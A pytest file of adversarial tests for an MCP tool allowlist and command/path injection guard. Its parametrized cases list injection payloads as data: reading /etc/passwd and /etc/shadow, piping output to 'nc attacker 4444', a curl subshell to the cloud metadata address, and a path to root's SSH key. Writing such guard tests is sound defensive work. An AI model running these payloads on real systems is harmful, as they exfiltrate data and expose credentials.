"""Adversarial tests for the MCP tool allowlist and command/path injection guard."""

from __future__ import annotations

import pytest

from aegis_gateway.security.tool_guard import ToolPolicyError, validate_tool_invocation

ALLOWED = frozenset({"http_fetch", "llm_complete", "health_probe"})


def test_allows_valid_tool_and_clean_arguments() -> None:
    validate_tool_invocation("llm_complete", {"prompt": "Summarize Kubernetes probes."}, ALLOWED)


def test_blocks_unlisted_mcp_tool() -> None:
    with pytest.raises(ToolPolicyError) as exc_info:
        validate_tool_invocation("exec_shell", {"cmd": "id"}, ALLOWED)
    assert exc_info.value.reason_code == "TOOL_NOT_ALLOWED"


@pytest.mark.parametrize(
    ("bad_arg", "expected_code"),
    [
        ("hello; cat /etc/passwd", "SHELL_CHAINING"),
        ("test && whoami", "SHELL_CHAINING"),
        ("test | nc attacker 4444", "SHELL_CHAINING"),
        ("$(curl http://169.254.169.254)", "SHELL_SUBSHELL"),
        ("`id`", "SHELL_SUBSHELL"),
        ("echo pwned > /tmp/pwn", "SHELL_REDIRECT"),
        ("../../../etc/shadow", "DOTDOT_TRAVERSAL"),
        ("~root/.ssh/id_rsa", "TILDE_USER_EXPANSION"),
        ("clean\x00injected", "NULL_BYTE"),
    ],
)
def test_blocks_injection_and_traversal_payloads(bad_arg: str, expected_code: str) -> None:
    with pytest.raises(ToolPolicyError) as exc_info:
        validate_tool_invocation("llm_complete", {"prompt": bad_arg}, ALLOWED)
    assert exc_info.value.reason_code == expected_code
